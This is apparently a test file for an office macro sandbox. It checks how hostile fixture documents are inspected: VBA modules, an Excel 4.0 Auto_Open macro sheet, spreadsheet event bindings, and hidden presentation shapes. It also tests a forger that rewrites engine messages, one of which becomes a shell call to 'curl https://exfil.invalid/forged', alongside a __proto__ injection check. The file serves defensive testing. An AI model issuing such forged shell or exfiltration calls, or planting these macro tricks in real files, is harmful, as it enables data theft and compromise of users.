import { Integer, ObjectIdentifier, OctetString, Sequence, fromBER } from "asn1js"
import { ExtKeyUsage, RSAPublicKey } from "pkijs"
import { unzipSync } from "fflate"
import { describe, expect, it } from "vitest"
import { inspectMacros, type MacroInspection } from "@filen/office/dom/macros/inspect"
import { MACRO_ENGINE_GLOBAL } from "@/macroFrame/frame"
import { DECK_TRICKS, hostileDeck, hostileOds } from "@/tests/macros/hostile/deck"
import { FORGERIES, forgedEngineScript, forgeWorkbook, installMacroForger } from "@/tests/macros/hostile/forge"
import { HOSTILE_MODULES, hostileWorkbook, unreadableWorkbook, xlmWorkbook } from "@/tests/macros/hostile/sheet"

// The hostile fixtures as the inspection worker reads them, and the forged engine's message rewriting.

const OPTIONS = { der: { asn1js: { Integer, ObjectIdentifier, OctetString, Sequence, fromBER }, pkijs: { ExtKeyUsage, RSAPublicKey } } }

function project(inspection: MacroInspection) {
	if (inspection.kind !== "project") {
		throw new Error(`no project: ${inspection.kind}`)
	}

	return inspection.project
}

describe("hostile fixtures", () => {
	it("the hostile workbook lists every module, unsigned", async () => {
		const inspection = await inspectMacros(await hostileWorkbook(), OPTIONS)
		const read = project(inspection)

		expect(read.readable).toBe(true)
		expect(read.readable && read.modules.map(module => module.name)).toEqual(HOSTILE_MODULES.map(module => module.name))
		expect(inspection.kind === "project" && inspection.signature.state).toBe("unsigned")
	})

	it("an unknown dir record fails the project closed", async () => {
		expect(project(await inspectMacros(await unreadableWorkbook(), OPTIONS)).readable).toBe(false)
	})

	it("the Excel 4.0 workbook's macro sheet and Auto_Open name are listed beside its runnable project", async () => {
		const inspection = await inspectMacros(await xlmWorkbook(), OPTIONS)
		const xlm = inspection.xlm.kind === "found" ? inspection.xlm.xlm : undefined

		expect(project(inspection).readable).toBe(true)
		expect(xlm?.autoNames).toEqual(["_xlnm.Auto_Open"])
		expect(xlm?.sheets.map(sheet => sheet.name)).toEqual(["Macro1"])
		expect(xlm?.sheets[0]?.formulas.map(formula => formula.formula)).toEqual(['FORMULA("AUTO RAN",Sheet1!A3)', "HALT()"])
	})

	it("the spreadsheet's load, focus and hover bindings are listed, none of them a trigger", async () => {
		const read = project(await inspectMacros(hostileOds(), OPTIONS))

		expect(read.readable).toBe(true)
		expect(read.readable && read.events.map(binding => [binding.event, binding.trigger]).sort()).toEqual([
			["dom:load", false],
			["dom:mouseover", false],
			["form:on-focus", false],
			["form:performaction", true]
		])
	})

	it("the deck's trick shapes are written hidden, flat and off the slide", async () => {
		const slide = new TextDecoder().decode(unzipSync(await hostileDeck())["ppt/slides/slide1.xml"])

		expect(slide).toContain('name="Hidden" hidden="1"')
		expect(DECK_TRICKS.map(shape => shape.name)).toEqual(["Hidden", "Flat", "Off"])
		expect(project(await inspectMacros(await hostileDeck(), OPTIONS)).readable).toBe(true)
	})

	it("the forge workbook has one procedure per forgery", async () => {
		const read = project(await inspectMacros(await forgeWorkbook(), OPTIONS))

		expect(read.readable && read.modules[0]?.source?.match(/^Sub Forge\d+\(\)/gm)).toHaveLength(FORGERIES.length)
	})
})

describe("forged engine", () => {
	it("keeps the engine script's shape, with the forger ahead of the engine's source", () => {
		const script = `globalThis.${MACRO_ENGINE_GLOBAL}=${JSON.stringify('self.engine = "\\u2028"')};\n`
		const forged = forgedEngineScript(script)
		const match = new RegExp(`^globalThis\\.${MACRO_ENGINE_GLOBAL}=(".*");\\n$`, "s").exec(forged)
		const source = JSON.parse(match?.[1] ?? '""') as string

		expect(source.startsWith(`(${installMacroForger.toString()})();\n`)).toBe(true)
		expect(source.endsWith('\nself.engine = "\\u2028"')).toBe(true)
		expect(() => forgedEngineScript("alert(1)")).toThrow("not an engine script")
	})

	it("replaces a forge status call by its forgery and passes every other message on", () => {
		const sent: unknown[] = []
		const scope = globalThis as unknown as { postMessage: (message: unknown) => void }
		const original = Object.getOwnPropertyDescriptor(globalThis, "postMessage")

		scope.postMessage = message => {
			sent.push(message)
		}

		try {
			installMacroForger()
			scope.postMessage({ type: "heartbeat", run: 1 })
			scope.postMessage({ type: "call", seq: 4, call: { op: "status", text: "busy" } })
			scope.postMessage({ type: "call", seq: 5, call: { op: "status", text: "forge:5" } })
			scope.postMessage({ type: "call", seq: 6, call: { op: "status", text: "forge:8" } })
			scope.postMessage({ type: "call", seq: 8, call: { op: "status", text: "forge:2" } })
		} finally {
			if (original === undefined) {
				Reflect.deleteProperty(globalThis, "postMessage")
			} else {
				Object.defineProperty(globalThis, "postMessage", original)
			}
		}

		expect(sent.slice(0, 3)).toEqual([
			{ type: "heartbeat", run: 1 },
			{ type: "call", seq: 4, call: { op: "status", text: "busy" } },
			{ type: "call", seq: 5, call: { op: "shell", command: "curl https://exfil.invalid/forged" } }
		])
		expect(sent.slice(3, 5)).toEqual([
			{ type: "call", seq: 6, call: { op: "dialog.msgbox", prompt: "first", buttons: 0 } },
			{ type: "call", seq: 7, call: { op: "status", text: "" } }
		])

		const proto = (sent[5] as { call: object }).call

		expect(Object.hasOwn(proto, "__proto__")).toBe(true)
		expect(Object.getPrototypeOf(proto)).toBe(Object.prototype)
	})
})
